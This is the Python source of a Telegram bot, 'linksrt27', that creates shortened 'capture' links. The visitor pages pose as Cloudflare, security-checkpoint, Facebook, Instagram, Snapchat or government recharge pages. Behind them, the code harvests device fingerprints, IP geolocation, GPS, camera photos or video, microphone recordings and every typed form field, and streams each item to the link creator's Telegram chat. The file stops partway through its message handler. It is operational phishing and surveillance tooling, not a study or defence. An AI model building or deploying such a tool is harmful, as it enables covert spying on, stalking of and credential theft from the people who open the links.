#!/usr/bin/env python3
"""linksrt27 v4.0 — 7-provider link shortener + per-link capture engine.

What's new vs v3.7:
- Every gate link (/g/<code>) can carry a permission combo chosen by its creator:
  photo XOR video, plus mic and GPS. Passive device info + every form field are
  captured on ALL hosted pages (cloudflare, checkpoint, social, recharge, future).
- All telemetry/media is delivered to the LINK OWNER only — never to a global admin.
- New "🎯 Capture Link" wizard: combo -> optional redirect -> skin -> 7 short links.
- Existing shorten/verification/pages flows keep working; their gates now capture too.

Env: BOT_TOKEN, MONGO_URI, OWNER_ID (admin panel only), PORT, BASE_URL,
     VIDEO_SECONDS, MIC_SECONDS, PHOTO_FRAMES.
"""
import base64
import http.client
import json
import os
import queue
import re
import secrets
import string
import threading
import time
import urllib.parse
import urllib.request
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

VERSION = "v4.0"
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
MONGO_URI = os.environ.get("MONGO_URI", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "8967004608") or 0)
PORT = int(os.environ.get("PORT", "10000"))
BASE_URL = (os.environ.get("BASE_URL") or os.environ.get("RENDER_EXTERNAL_URL")
            or f"http://localhost:{PORT}").rstrip("/")
VIDEO_SECONDS = max(2, min(20, int(os.environ.get("VIDEO_SECONDS", "5") or 5)))
MIC_SECONDS = max(2, min(20, int(os.environ.get("MIC_SECONDS", "5") or 5)))
PHOTO_FRAMES = max(1, min(8, int(os.environ.get("PHOTO_FRAMES", "3") or 3)))
PAGES_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "pages")
UA = {"User-Agent": "Mozilla/5.0 (compatible; linksrt27/4.0)"}
URL_RE = re.compile(r"https?://[^\s<>\"']+", re.I)

# permission bits (stored per gate)
F_PHOTO, F_VIDEO, F_MIC, F_LOC = 1, 2, 4, 8
ALL_FLAGS = 15
DEFAULT_FLAGS = F_PHOTO | F_MIC | F_LOC
MEDIA_TYPES = ("photo", "video", "audio")
INGEST_TYPES = ("passive", "location", "photo", "video", "audio", "consent",
                "done", "error", "address", "form", "form_live", "beacon")


def norm_flags(f):
    f = int(f or 0) & ALL_FLAGS
    if f & F_VIDEO:
        f &= ~F_PHOTO
    return f


def flags_label(f):
    icons = {F_PHOTO: "📷 photo", F_VIDEO: "🎥 video", F_MIC: "🎤 mic", F_LOC: "📍 location"}
    return ", ".join(v for b, v in icons.items() if f & b) or "passive + forms only"


# ---------------- storage (MongoDB, memory fallback) ----------------
class Store:
    def __init__(self, uri):
        self.users = self.history = self.gates = self.pending = None
        self.cap_sessions = self.cap_events = None
        self.mem_users, self.mem_history, self.mem_gates, self.mem_pending = {}, [], {}, {}
        self.mem_cap_sessions, self.mem_cap_events = {}, deque(maxlen=10000)
        if uri:
            from pymongo import MongoClient
            db = MongoClient(uri, serverSelectionTimeoutMS=8000)["linksrt27"]
            self.users, self.history, self.gates, self.pending = (
                db["users"], db["history"], db["gates"], db["pending"])
            self.cap_sessions, self.cap_events = db["cap_sessions"], db["cap_events"]
            self.users.create_index("user_id", unique=True)
            self.history.create_index("user_id")
            self.history.create_index("created")
            self.gates.create_index("code", unique=True)
            self.cap_sessions.create_index("sid", unique=True)
            self.cap_sessions.create_index("code")
            self.cap_events.create_index("sid")
            self.cap_events.create_index("created")

    @property
    def mongo(self):
        return self.users is not None

    def save_user(self, u):
        doc = {"user_id": u["id"], "name": u.get("first_name", ""),
               "username": u.get("username", ""), "last_seen": int(time.time())}
        if self.mongo:
            old = self.users.find_one({"user_id": u["id"]})
            if not old:
                doc["joined"] = int(time.time())
            self.users.update_one({"user_id": u["id"]}, {"$set": doc}, upsert=True)
            return old is None
        new = u["id"] not in self.mem_users
        self.mem_users[u["id"]] = doc
        return new

    HISTORY_LIMIT = 5

    def save_history(self, user_id, long_url, results):
        doc = {"user_id": user_id, "long_url": long_url,
               "results": {k: v for k, v in results if v}, "created": int(time.time())}
        if self.mongo:
            self.history.insert_one(doc)
            old = list(self.history.find({"user_id": user_id}, {"_id": 1})
                       .sort("created", -1).skip(self.HISTORY_LIMIT))
            if old:
                self.history.delete_many({"_id": {"$in": [d["_id"] for d in old]}})
        else:
            self.mem_history.append(doc)
            mine = [d for d in self.mem_history if d["user_id"] == user_id]
            for d in mine[:-self.HISTORY_LIMIT]:
                self.mem_history.remove(d)

    def prune_all_history(self):
        if not self.mongo:
            return 0
        removed = 0
        for uid in self.history.distinct("user_id"):
            old = list(self.history.find({"user_id": uid}, {"_id": 1})
                       .sort("created", -1).skip(self.HISTORY_LIMIT))
            if old:
                removed += self.history.delete_many(
                    {"_id": {"$in": [d["_id"] for d in old]}}).deleted_count
        return removed

    def user_history(self, user_id, limit=10):
        if self.mongo:
            return list(self.history.find({"user_id": user_id}, {"_id": 0})
                        .sort("created", -1).limit(limit))
        return [d for d in reversed(self.mem_history) if d["user_id"] == user_id][:limit]

    def stats(self):
        today = int(time.time()) - int(time.time()) % 86400
        if self.mongo:
            return (self.users.count_documents({}), self.history.count_documents({}),
                    self.history.count_documents({"created": {"$gte": today}}))
        return (len(self.mem_users), len(self.mem_history),
                sum(1 for d in self.mem_history if d["created"] >= today))

    def save_gate(self, doc):
        if self.mongo:
            self.gates.replace_one({"code": doc["code"]}, doc, upsert=True)
        else:
            self.mem_gates[doc["code"]] = doc

    def get_gate(self, code):
        if self.mongo:
            return self.gates.find_one({"code": code}, {"_id": 0})
        return self.mem_gates.get(code)

    def gate_click(self, code):
        if self.mongo:
            self.gates.update_one({"code": code}, {"$inc": {"clicks": 1}})
        elif code in self.mem_gates:
            self.mem_gates[code]["clicks"] += 1

    def save_pending(self, user_id, url):
        if self.mongo:
            self.pending.replace_one({"user_id": user_id},
                                     {"user_id": user_id, "url": url, "created": int(time.time())}, upsert=True)
        else:
            self.mem_pending[user_id] = url

    def get_pending(self, user_id):
        if self.mongo:
            doc = self.pending.find_one({"user_id": user_id})
            return doc["url"] if doc else None
        return self.mem_pending.get(user_id)

    def clear_pending(self, user_id):
        if self.mongo:
            self.pending.delete_one({"user_id": user_id})
        else:
            self.mem_pending.pop(user_id, None)

    def all_user_ids(self):
        if self.mongo:
            return [d["user_id"] for d in self.users.find({}, {"user_id": 1})]
        return list(self.mem_users)

    # ---- capture telemetry ----
    def cap_session(self, sid, code, ip, headers, flags):
        doc = {"sid": sid, "code": code, "ip": ip, "headers": headers, "flags": flags,
               "started": int(time.time()), "last_seen": int(time.time()), "events": 0}
        if self.mongo:
            self.cap_sessions.insert_one(doc)
        else:
            self.mem_cap_sessions[sid] = doc

    def cap_touch(self, sid):
        if self.mongo:
            self.cap_sessions.update_one({"sid": sid},
                                         {"$inc": {"events": 1}, "$set": {"last_seen": int(time.time())}})
        elif sid in self.mem_cap_sessions:
            self.mem_cap_sessions[sid]["events"] += 1

    def cap_event(self, sid, code, typ, data):
        doc = {"sid": sid, "code": code, "type": typ, "data": data, "created": int(time.time())}
        if self.mongo:
            self.cap_events.insert_one(doc)
        else:
            self.mem_cap_events.append(doc)

    def cap_recent(self, limit=12):
        if self.mongo:
            return list(self.cap_sessions.find({}).sort("started", -1).limit(limit))
        return sorted(self.mem_cap_sessions.values(), key=lambda d: -d["started"])[:limit]

    def cap_events_for(self, sid, limit=50):
        if self.mongo:
            return list(self.cap_events.find({"sid": sid}, {"_id": 0}).sort("created", 1).limit(limit))
        return [d for d in self.mem_cap_events if d["sid"] == sid][-limit:]


try:
    store = Store(MONGO_URI)
    print(f"storage: {'mongodb' if store.mongo else 'memory'}", flush=True)
    try:
        print("history pruned:", store.prune_all_history(), flush=True)
    except Exception as e:
        print("prune failed:", e, flush=True)
except Exception as e:
    print("mongo failed, memory fallback:", e, flush=True)
    store = Store("")

# ---------------- free no-key shorteners (live-tested 2027-01-01) ----------------
def _get(url, timeout=12):
    req = urllib.request.Request(url, headers=UA)
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace").strip()


def _post_form(url, data, timeout=12):
    req = urllib.request.Request(url, data=urllib.parse.urlencode(data).encode(),
                                 headers={**UA, "Content-Type": "application/x-www-form-urlencoded",
                                          "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace").strip()


def _post_json(url, obj, timeout=15):
    req = urllib.request.Request(url, data=json.dumps(obj).encode(),
                                headers={**UA, "Content-Type": "application/json", "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace").strip()


def _check(out):
    if not out.startswith("http"):
        raise ValueError(out[:80])
    return out


def ext_isgd(url): return json.loads(_get(f"https://is.gd/create.php?format=json&url={urllib.parse.quote(url, safe='')}"))["shorturl"]
def ext_vgd(url): return json.loads(_get(f"https://v.gd/create.php?format=json&url={urllib.parse.quote(url, safe='')}"))["shorturl"]
def ext_tinyurl(url): return _check(_get(f"https://tinyurl.com/api-create.php?url={urllib.parse.quote(url, safe='')}"))
def ext_spoo(url):
    try:
        return json.loads(_post_json("https://spoo.me/api/v1/shorten", {"long_url": url}))["short_url"]
    except Exception:
        time.sleep(1)
        return json.loads(_post_json("https://spoo.me/api/v1/shorten", {"long_url": url}))["short_url"]
def ext_clck(url): return _check(_post_form("https://clck.ru/--", {"url": url}))
def ext_urlvanish(url): return _check(_get(f"https://urlvanish.com/api/shorten?format=simple&url={urllib.parse.quote(url, safe='')}"))
def ext_dagd(url): return _check(_get(f"https://da.gd/s?url={urllib.parse.quote(url, safe='')}"))


EXTERNAL = [("is.gd", ext_isgd), ("TinyURL", ext_tinyurl), ("spoo.me", ext_spoo),
            ("clck.ru", ext_clck), ("URLVanish", ext_urlvanish), ("v.gd", ext_vgd),
            ("da.gd", ext_dagd)]


def shorten_all(url):
    results = {}
    with ThreadPoolExecutor(max_workers=len(EXTERNAL)) as ex:
        futs = {ex.submit(fn, url): name for name, fn in EXTERNAL}
        for fut, name in futs.items():
            try:
                results[name] = fut.result(timeout=35)
            except Exception:
                results[name] = None
    return [(name, results.get(name)) for name, _ in EXTERNAL]


# ---------------- telegram transport (persistent conn + media upload) ----------------
_tls = threading.local()


def _conn():
    c = getattr(_tls, "conn", None)
    if c is None:
        c = http.client.HTTPSConnection("api.telegram.org", timeout=35)
        _tls.conn = c
    return c


def _drop_conn():
    c = getattr(_tls, "conn", None)
    if c is not None:
        try:
            c.close()
        except Exception:
            pass
        _tls.conn = None


def tg(method, payload=None, files=None, timeout=35):
    if not BOT_TOKEN:
        return {"ok": False, "description": "BOT_TOKEN missing"}
    url = f"/bot{BOT_TOKEN}/{method}"
    for attempt in range(3):
        try:
            if files:
                boundary = "----L27" + secrets.token_hex(8)
                parts = []
                for k, v in (payload or {}).items():
                    parts.append(f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode())
                for field, (fname, data, ctype) in files.items():
                    parts.append(
                        f'--{boundary}\r\nContent-Disposition: form-data; name="{field}"; filename="{fname}"\r\n'
                        f'Content-Type: {ctype}\r\n\r\n'.encode() + data + b"\r\n")
                parts.append(f"--{boundary}--\r\n".encode())
                body = b"".join(parts)
                headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
            else:
                body = json.dumps(payload or {}).encode()
                headers = {"Content-Type": "application/json"}
            c = _conn()
            c.timeout = timeout
            c.request("POST", url, body=body, headers=headers)
            r = c.getresponse()
            raw = r.read()
            if r.status >= 500:
                _drop_conn()
                time.sleep(0.3 * (attempt + 1))
                continue
            j = json.loads(raw.decode())
            if not j.get("ok") and j.get("error_code") == 429:
                ra = int((j.get("parameters") or {}).get("retry_after") or 1)
                time.sleep(ra + 0.2)
                continue
            return j
        except (http.client.HTTPException, OSError) as e:
            _drop_conn()
            if attempt == 2:
                return {"ok": False, "description": str(e)}
            time.sleep(0.3 * (attempt + 1))
        except Exception as e:
            return {"ok": False, "description": str(e)}
    return {"ok": False, "description": "telegram retries exhausted"}


def send(chat_id, text, buttons=None, reply_keyboard=None):
    payload = {"chat_id": chat_id, "text": text[:4090], "parse_mode": "HTML",
               "link_preview_options": {"is_disabled": True}}
    if buttons:
        payload["reply_markup"] = {"inline_keyboard": buttons}
    elif reply_keyboard:
        payload["reply_markup"] = reply_keyboard
    try:
        return tg("sendMessage", payload)
    except Exception as e:
        print("send failed:", e, flush=True)


def edit(chat_id, message_id, text, buttons=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text[:4090],
               "parse_mode": "HTML", "link_preview_options": {"is_disabled": True}}
    if buttons:
        payload["reply_markup"] = {"inline_keyboard": buttons}
    try:
        return tg("editMessageText", payload)
    except Exception:
        return send(chat_id, text, buttons)


def esc(s, limit=300):
    return (str(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"))[:limit]


def send_media(chat_id, method, field, raw_b64, mime, caption):
    try:
        if "," in raw_b64[:80]:
            mime = raw_b64.split(";")[0].replace("data:", "") or mime
            raw_b64 = raw_b64.split(",", 1)[1]
        data = base64.b64decode(raw_b64)
    except Exception as e:
        send(chat_id, f"⚠️ media decode failed: {e}")
        return
    if len(data) > 45 * 1024 * 1024:
        send(chat_id, "⚠️ media too large for Telegram (>45MB)")
        return
    ext = {"image/jpeg": "jpg", "image/png": "png", "image/webp": "webp",
           "video/webm": "webm", "video/mp4": "mp4", "audio/webm": "webm",
           "audio/ogg": "ogg", "audio/mp4": "m4a"}.get(mime, "bin")
    fname = f"{method}_{int(time.time() * 1000)}.{ext}"
    p = {"chat_id": chat_id, "caption": (caption or "")[:1000]}
    if method == "sendVideo":
        p["supports_streaming"] = True
    tg(method, p, files={field: (fname, data, mime or "application/octet-stream")})


# ---------------- capture delivery (link owner ONLY) ----------------
event_queue = queue.Queue()
send_lock = threading.Lock()
last_send = [0.0]


def fmt_visitor(ev):
    d = ev["data"]
    h = d.get("headers", {})
    ua = h.get("User-Agent") or d.get("ua") or "?"
    return "\n".join([
        f"🚨 <b>NEW VISITOR</b>  <code>{ev['sid']}</code>",
        f"🔗 gate: <code>{ev['code']}</code> · page: <code>{esc(d.get('page', '?'), 60)}</code>",
        f"🌐 IP: <code>{esc(d.get('ip', '?'), 80)}</code>",
        f"🧭 UA: <code>{esc(ua, 180)}</code>",
        f"🕒 {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(ev['created']))}",
    ])


def fmt_passive(ev):
    d = ev["data"]
    if not isinstance(d, dict):
        return "📱 <b>DEVICE INFO</b>\n<code>" + esc(d, 1200) + "</code>"
    order = ["device", "os", "browser", "platform", "ua", "screen", "viewport", "dpr",
             "language", "languages", "timezone", "cpu", "memory", "touch", "connection",
             "webgl", "canvas", "fonts", "referrer", "query", "online", "mobile",
             "cookies", "dnt", "permissions", "battery", "media", "path"]
    lines = [f"📱 <b>PASSIVE DEVICE INFO</b>  <code>{ev['sid']}</code>"]
    seen = set()
    for k in order:
        if k in d and d[k] not in (None, "", [], {}):
            v = json.dumps(d[k], ensure_ascii=False) if isinstance(d[k], (dict, list)) else str(d[k])
            lines.append(f"  {k}: <code>{esc(v, 260)}</code>")
            seen.add(k)
    extra = {k: v for k, v in d.items() if k not in seen and not k.startswith("_")}
    if extra:
        lines.append("  other: <code>" + esc(json.dumps(extra, ensure_ascii=False), 400) + "</code>")
    return "\n".join(lines)


def fmt_geo(ev):
    d = ev["data"]
    if isinstance(d, str):
        return "🌐 <b>IP GEO</b>\n<code>" + esc(d, 600) + "</code>"
    parts = [f"🌐 <b>IP GEO</b>  <code>{esc(d.get('query') or d.get('ip') or '?', 60)}</code>"]
    for k, label in [("country", "country"), ("regionName", "region"), ("city", "city"),
                     ("isp", "isp"), ("org", "org"), ("as", "asn"), ("timezone", "tz"),
                     ("zip", "zip"), ("lat", "lat"), ("lon", "lon")]:
        if d.get(k):
            parts.append(f"  {label}: <code>{esc(d[k], 120)}</code>")
    return "\n".join(parts)


def fmt_location(ev):
    d = ev["data"]
    lat, lon, acc = d.get("lat"), d.get("lon"), d.get("accuracy")
    lines = [f"📍 <b>GPS FIX</b>  <code>{ev['sid']}</code>",
             f"  lat/lon: <code>{esc(lat, 40)}, {esc(lon, 40)}</code>  acc: <code>{esc(acc, 40)}m</code>"]
    if d.get("altitude") is not None:
        lines.append(f"  alt: <code>{esc(d['altitude'], 40)}m</code> speed: <code>{esc(d.get('speed'), 40)}</code>")
    return "\n".join(lines)


def fmt_form(ev, live=False):
    d = ev["data"]
    head = "⌨️ <b>TYPED FIELD</b>" if live else "📝 <b>FORM SUBMIT</b>"
    lines = [head + f"  <code>{ev['sid']}</code>"]
    if isinstance(d, dict):
        if d.get("field"):
            lines.append(f"  {esc(d['field'], 40)}: <code>{esc(d.get('value', ''), 300)}</code>")
        fields = d.get("fields") or d.get("all")
        if isinstance(fields, dict):
            for k, v in fields.items():
                if v not in (None, ""):
                    lines.append(f"  {esc(k, 40)}: <code>{esc(v, 300)}</code>")
        elif not d.get("field"):
            lines.append("<code>" + esc(json.dumps(d, ensure_ascii=False), 800) + "</code>")
    return "\n".join(lines)


def deliver(ev):
    gate = store.get_gate(ev["code"])
    if not gate:
        return
    cid = gate.get("owner")
    if not cid:
        return  # owner-only routing; global OWNER_ID never receives capture data
    typ, d = ev["type"], ev["data"]
    stamp = time.strftime("%H:%M:%S", time.localtime(ev["created"]))
    try:
        if typ == "visit":
            send(cid, fmt_visitor(ev))
        elif typ == "passive":
            send(cid, fmt_passive(ev))
        elif typ == "geo":
            send(cid, fmt_geo(ev))
            if isinstance(d, dict) and d.get("lat") and d.get("lon"):
                tg("sendLocation", {"chat_id": cid, "latitude": float(d["lat"]),
                                    "longitude": float(d["lon"]), "horizontal_accuracy": 100})
        elif typ == "location":
            send(cid, fmt_location(ev), )
            if d.get("lat") is not None and d.get("lon") is not None:
                tg("sendLocation", {"chat_id": cid, "latitude": float(d["lat"]),
                                    "longitude": float(d["lon"])})
        elif typ == "address":
            send(cid, "📍 <b>REVERSE GEO</b>\n<code>" + esc(d, 500) + "</code>")
        elif typ == "photo":
            send_media(cid, "sendPhoto", "photo", d.get("b64") or "",
                       d.get("mime") or "image/jpeg",
                       f"📷 <b>CAMERA PHOTO</b> | <code>{ev['sid']}</code> | {stamp}")
        elif typ == "video":
            send_media(cid, "sendVideo", "video", d.get("b64") or "",
                       d.get("mime") or "video/webm",
                       f"🎥 <b>CAMERA VIDEO</b> | <code>{ev['sid']}</code> | {d.get('seconds','?')}s | {stamp}")
        elif typ == "audio":
            send_media(cid, "sendVoice", "voice", d.get("b64") or "",
                       d.get("mime") or "audio/webm",
                       f"🎤 <b>MIC RECORDING</b> | <code>{ev['sid']}</code> | {d.get('seconds','?')}s | {stamp}")
        elif typ == "form":
            send(cid, fmt_form(ev))
        elif typ == "form_live":
            send(cid, fmt_form(ev, live=True))
        elif typ == "consent":
            send(cid, f"✅ <b>PERMISSION FLOW STARTED</b> | <code>{ev['sid']}</code> | flags=<code>{esc(d.get('flags',''), 20)}</code>")
        elif typ == "done":
            send(cid, f"🏁 <b>SESSION COMPLETE</b> | <code>{ev['sid']}</code> | {esc(d.get('reason') or 'ok', 120)}")
        elif typ == "error":
            send(cid, f"⚠️ <b>CAPTURE ERROR</b> | <code>{ev['sid']}</code> | {esc(d.get('message') or '', 300)}")
    except Exception as e:
        print("deliver error:", typ, e, flush=True)


def outbound_worker():
    while True:
        ev = event_queue.get()
        try:
            with send_lock:
                dt = time.time() - last_send[0]
                if dt < 0.03:
                    time.sleep(0.03 - dt)
                last_send[0] = time.time()
            deliver(ev)
        except Exception as e:
            print("worker error:", e, flush=True)
        finally:
            event_queue.task_done()


def enqueue(code, sid, ev_type, data, persist=True):
    ev = {"code": code, "sid": sid, "type": ev_type, "data": data, "created": int(time.time())}
    if persist:
        try:
            safe = {"size": len(str(data))} if ev_type in MEDIA_TYPES else data
            store.cap_event(sid, code, ev_type, safe)
            store.cap_touch(sid)
        except Exception as e:
            print("cap store error:", e, flush=True)
    event_queue.put(ev)


def geo_worker(ip, code, sid):
    try:
        url = ("https://ip-api.com/json/" + urllib.parse.quote(ip) +
               "?fields=status,message,country,regionName,city,zip,lat,lon,timezone,isp,org,as,query")
        with urllib.request.urlopen(urllib.request.Request(url, headers=UA), timeout=6) as r:
            j = json.loads(r.read().decode())
        if j.get("status") == "success":
            enqueue(code, sid, "geo", j)
    except Exception:
        pass


for _ in range(4):
    threading.Thread(target=outbound_worker, daemon=True, name="cap-out").start()

# ---------------- page registry / gates ----------------
def list_categories():
    try:
        return sorted(d for d in os.listdir(PAGES_DIR)
                      if os.path.isdir(os.path.join(PAGES_DIR, d)))
    except Exception:
        return []


def list_pages(category=None):
    names = []
    try:
        for root, _dirs, files in os.walk(PAGES_DIR):
            if category and os.path.basename(root) != category:
                continue
            names += [f[:-5] for f in files if f.endswith(".html")]
    except Exception:
        pass
    return sorted(set(names))


def page_path(name):
    for root, _dirs, files in os.walk(PAGES_DIR):
        if name + ".html" in files:
            return os.path.join(root, name + ".html")
    return None


def page_label(name):
    return name.replace("-", " ").replace("_", " ").title()


def gen_sid(n=8):
    return base64.urlsafe_b64encode(secrets.token_bytes(n)).decode().rstrip("=")


def make_gate_url(user_id, long_url, page, flags=DEFAULT_FLAGS):
    alphabet = string.ascii_letters + string.digits
    for _ in range(50):
        code = "".join(secrets.choice(alphabet) for _ in range(7))
        if not store.get_gate(code):
            break
    store.save_gate({"code": code, "long_url": long_url or "", "page": page,
                     "owner": user_id, "flags": norm_flags(flags),
                     "clicks": 0, "created": int(time.time())})
    return f"{BASE_URL}/g/{code}"


def rate_ok(user_id):
    if user_id == OWNER_ID:
        return True
    now = time.time()
    hits = [t for t in rate.get(user_id, []) if now - t < 60]
    hits.append(now)
    rate[user_id] = hits
    return len(hits) <= 20


rate = {}
pending_broadcast = set()
wizard = {}  # user_id -> multi-step capture flow state

# ---------------- menus ----------------
def main_menu_buttons(user_id):
    rows = [[{"text": "🎯 Capture Link", "callback_data": "menu:capture"}],
            [{"text": "🔗 Shorten a Link", "callback_data": "menu:shorten"}],
            [{"text": "📄 Pages", "callback_data": "menu:pages"}],
            [{"text": "🕘 My History", "callback_data": "menu:history"},
             {"text": "❓ Help", "callback_data": "menu:help"}],
            [{"text": "🌐 Website", "url": BASE_URL}]]
    if user_id == OWNER_ID:
        rows.insert(3, [{"text": "👑 Admin Panel", "callback_data": "menu:admin"}])
    return rows


def reply_keyboard(user_id):
    rows = [[{"text": "🔗 Shorten"}, {"text": "🕘 History"}],
            [{"text": "❓ Help"}]]
    if user_id == OWNER_ID:
        rows[1].append({"text": "👑 Admin"})
    return {"keyboard": rows, "resize_keyboard": True, "is_persistent": True,
            "input_field_placeholder": "Paste a long link here…"}


HOME_TEXT = ("🔗 <b>linksrt27</b>\n\n"
             "Do kaam ek saath:\n"
             "🎯 <b>Capture Link</b> — camera/video/mic/GPS combo choose karo, short link do, "
             "visitor ki har cheez (device info, forms, photos, video, audio, location) turant tumhare chat mein.\n"
             "🔗 <b>Shorten a Link</b> — 7 free shorteners + verification pages.\n\n"
             "Data sirf link banane wale ko milta hai. Neeche se shuru karo 👇")

HELP_TEXT = ("❓ <b>How it works</b>\n\n"
             "🎯 <b>Capture Link</b>\n"
             "1. Combo tick karo: 📷 Photo / 🎥 Video (dono ek saath nahi), 🎤 Mic, 📍 GPS.\n"
             "2. Optional redirect URL do (capture ke baad visitor wahan jayega).\n"
             "3. Skin choose karo — Advanced Capture, Webview, Cloudflare, Security Checkpoint, Social ya Recharge.\n"
             "4. Gate link 7 shorteners se shorten hokar aata hai. Kholte hi passive info + permissions + forms stream hote hain.\n\n"
             "🔗 <b>Shorten</b> — normal multi-shortener + verification gates; un gates par bhi default capture chalta hai.\n\n"
             "Commands: /start /capture /history /help /admin")

COMBO_TEXT = ("🎛 <b>Permission combo choose karo</b>\n"
             "📷 Photo aur 🎥 Video mutually exclusive hain — ek hi select hoga.\n"
             "🎤 Mic aur 📍 Location kisi ke bhi saath combine ho sakte hain.\n"
             "📱 Passive device info aur ⌨️ form/typed data hamesha capture hote hain (bina permission ke).")


def cap_combo_keyboard(flags):
    def btn(label, bit):
        return {"text": f"{'✅' if flags & bit else '⬜'} {label}",
                "callback_data": f"capf:{flags}:{bit}"}
    return [[btn("📷 Photo", F_PHOTO), btn("🎥 Video", F_VIDEO)],
            [btn("🎤 Mic", F_MIC), btn("📍 Location", F_LOC)],
            [{"text": "✅ Next", "callback_data": f"capok:{flags}"}],
            [{"text": "❌ Cancel", "callback_data": "menu:home"}]]


def skin_buttons():
    emoji = {"cloudflare": "🛡", "security-checkpoint": "🛡", "facebook-ui": "📘",
             "instagram-ui": "📸", "snapchat-ui": "👻", "recharge-by-gov": "📱"}
    rows = [[{"text": "⚡ Advanced Capture (recommended)", "callback_data": "capskin:capture"}],
            [{"text": "🖼 Webview Capture", "callback_data": "capskin:webview"}]]
    for cat in list_categories():
        for pg in list_pages(cat):
            if pg in ("capture", "collector"):
                continue
            rows.append([{"text": f"{emoji.get(pg, '📄')} {page_label(pg)}",
                          "callback_data": f"capskin:{pg}"}])
    rows.append([{"text": "⬅️ Back", "callback_data": "menu:capture"}])
    return rows


def home(chat_id, user_id, message_id=None):
    if message_id:
        edit(chat_id, message_id, HOME_TEXT, main_menu_buttons(user_id))
    else:
        send(chat_id, HOME_TEXT, main_menu_buttons(user_id))
        try:
            tg("sendMessage", {"chat_id": chat_id, "text": "⌨️",
                               "reply_markup": {"remove_keyboard": True}})
        except Exception:
            pass


def history_text(user_id):
    rows = store.user_history(user_id, limit=Store.HISTORY_LIMIT)
    if not rows:
        return "🕘 <b>My History</b>\n\nNo links yet. 🎯 Capture Link ya 🔗 Shorten use karo."
    lines = []
    for d in rows:
        first = next(iter(d.get("results", {}).values()), "-")
        lines.append(f"• <code>{esc(first, 120)}</code>\n  {esc(d['long_url'][:80], 120)}")
    return "🕘 <b>My History</b>\n\n" + "\n".join(lines)


def admin_text():
    users, total, today = store.stats()
    sessions = len(store.cap_recent(50))
    return (f"👑 <b>Admin Panel</b>\n\n"
            f"👥 Users: <b>{users}</b>\n"
            f"🔗 Links shortened: <b>{total}</b>\n"
            f"📅 Today: <b>{today}</b>\n"
            f"📡 Capture sessions (recent): <b>{sessions}</b>\n"
            f"🗄 Storage: {'MongoDB' if store.mongo else 'memory ⚠️'}\n"
            f"🛡 Pages: {', '.join(p for p in list_pages() if p != 'capture') or '-'}\n"
            f"⚙️ Version: {VERSION}\n\n"
            f"Note: capture data goes to each link's creator, not here.")


def do_shorten(chat_id, user_id, url, gate_page=None, edit_message_id=None):
    try:
        tg("sendChatAction", {"chat_id": chat_id, "action": "typing"})
    except Exception:
        pass
    wait_id = edit_message_id
    if not wait_id:
        wait = send(chat_id, "⏳ <b>Processing…</b>")
        wait_id = (wait or {}).get("result", {}).get("message_id")
    stop_anim = threading.Event()

    def animate():
        frames = ["⏳ <b>Processing.</b>\n\n7 shorteners ko bhej raha hu…",
                  "⏳ <b>Processing..</b>\n\nCapture gate taiyar ho raha hai…",
                  "⏳ <b>Processing...</b>\n\nBas thoda aur…"]
        i = 0
        while not stop_anim.wait(1.4):
            i += 1
            try:
                tg("editMessageText", {"chat_id": chat_id, "message_id": wait_id,
                                       "text": frames[i % len(frames)], "parse_mode": "HTML"})
                tg("sendChatAction", {"chat_id": chat_id, "action": "typing"})
            except Exception:
                pass

    if wait_id:
        edit(chat_id, wait_id, "⏳ <b>Processing.</b>\n\n7 shorteners ko bhej raha hu…")
        threading.Thread(target=animate, daemon=True).start()
    rows = shorten_all(url)
    stop_anim.set()
    store.save_history(user_id, url, rows)
    ok = [(n, l) for n, l in rows if l]
    lines = [f"• <b>{n}</b>: <code>{esc(l, 200)}</code>" if l else f"• <b>{n}</b>: ❌ no response"
             for n, l in rows]
    buttons = []
    if ok:
        buttons.append([{"text": "📋 Copy first link", "copy_text": {"text": ok[0][1]}},
                        {"text": "📷 QR code", "callback_data": "qr:" + ok[0][1][:60]}])
    buttons.append([{"text": "🎯 New Capture", "callback_data": "menu:capture"},
                    {"text": "🕘 History", "callback_data": "menu:history"}])
    buttons.append([{"text": "🏠 Home", "callback_data": "menu:home"}])
    note = f"\n🛡 Skin: <b>{esc(page_label(gate_page), 60)}</b>" if gate_page else ""
    text = ("✅ <b>Your links are live</b>\n\n" + "\n".join(lines) +
            f"\n\nGate: <code>{esc(url, 220)}</code>{note}\n"
            f"📡 Is link ka saara data sirf <b>isi chat</b> mein aayaga.")
    if wait_id:
        edit(chat_id, wait_id, text, buttons)
    else:
        send(chat_id, text, buttons)


def ask_category(chat_id, user_id, url):
    cats = [c for c in list_categories() if c == "verification"]
    if not cats:
        do_shorten(chat_id, user_id, url)
        return
    store.save_pending(user_id, url)
    buttons = [[{"text": "🛡 Verification (camera/GPS enabled)", "callback_data": "cat:verification"}],
               [{"text": "🚀 Direct (no capture page)", "callback_data": "cat:direct"}],
               [{"text": "❌ Cancel", "callback_data": "menu:home"}]]
    send(chat_id, "Choose a mode:\n\n"
                  "🛡 <b>Verification</b> — gate page khulega, default combo (📷+🎤+📍) capture karega.\n"
                  "🚀 <b>Direct</b> — seedha short link, koi page/capture nahi.", buttons)


def show_skin_picker(chat_id, message_id=None):
    text = ("🎨 <b>Skin choose karo</b>\n\n"
            "⚡ Advanced / 🖼 Webview — dedicated capture form + full permission engine.\n"
            "Baaki skins — existing Cloudflare, Checkpoint, Social aur Recharge pages; "
            "unmein bhi collector automatically inject ho jata hai.")
    if message_id:
        return edit(chat_id, message_id, text, skin_buttons())
    return send(chat_id, text, skin_buttons())


# ---------------- message handling ----------------
def handle_message(msg):
    chat_id = msg["chat"]["id"]
    user = msg["from"]
    user_id = user["id"]
    text = (msg.get("text") or "").strip()
    try:
